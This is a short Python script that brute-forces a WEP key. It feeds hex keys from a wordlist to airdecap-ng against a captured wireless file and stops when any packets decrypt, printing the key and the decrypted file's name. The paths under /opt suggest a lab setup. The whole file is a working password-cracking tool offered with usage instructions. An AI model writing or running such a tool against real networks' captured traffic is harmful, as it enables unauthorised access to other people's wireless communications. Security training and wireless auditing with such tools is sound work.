#!/usr/bin/env python3
"""
WEP Key Bruteforce Script
Tries hex keys from a wordlist against a WEP-encrypted capture using airdecap-ng.

Usage:
    python3 /opt/wep-bruteforce.py <capture.cap> [wordlist]

Default wordlist: /opt/wordlists/wep-keys.txt
"""

import subprocess
import sys
import os

def try_key(capfile, key):
    """Try decrypting a capture with a given WEP key using airdecap-ng."""
    result = subprocess.run(
        ["airdecap-ng", "-w", key, capfile],
        capture_output=True, text=True
    )
    # airdecap-ng reports "Number of decrypted WEP packets" in output
    for line in result.stdout.splitlines():
        if "decrypted WEP" in line:
            count = ''.join(c for c in line.split(":")[-1] if c.isdigit())
            if count and int(count) > 0:
                return True
    return False

def main():
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <capture.cap> [wordlist]")
        print(f"Default wordlist: /opt/wordlists/wep-keys.txt")
        sys.exit(1)

    capfile = sys.argv[1]
    wordlist = sys.argv[2] if len(sys.argv) > 2 else "/opt/wordlists/wep-keys.txt"

    if not os.path.isfile(capfile):
        print(f"[!] Capture file not found: {capfile}")
        sys.exit(1)

    if not os.path.isfile(wordlist):
        print(f"[!] Wordlist not found: {wordlist}")
        sys.exit(1)

    with open(wordlist) as f:
        keys = [line.strip() for line in f if line.strip()]

    print(f"[*] WEP Key Bruteforce")
    print(f"[*] Capture: {capfile}")
    print(f"[*] Wordlist: {wordlist} ({len(keys)} keys)")
    print()

    for i, key in enumerate(keys, 1):
        if i % 50 == 0 or i == 1:
            print(f"[*] Trying key {i}/{len(keys)}...", end="\r")

        if try_key(capfile, key):
            print(f"\n[+] KEY FOUND! [ {key} ]")
            print(f"[+] Decrypted file: {capfile.replace('.cap', '-dec.cap')}")
            sys.exit(0)

    print(f"\n[-] Exhausted {len(keys)} keys. Key not found.")
    sys.exit(1)

if __name__ == "__main__":
    main()
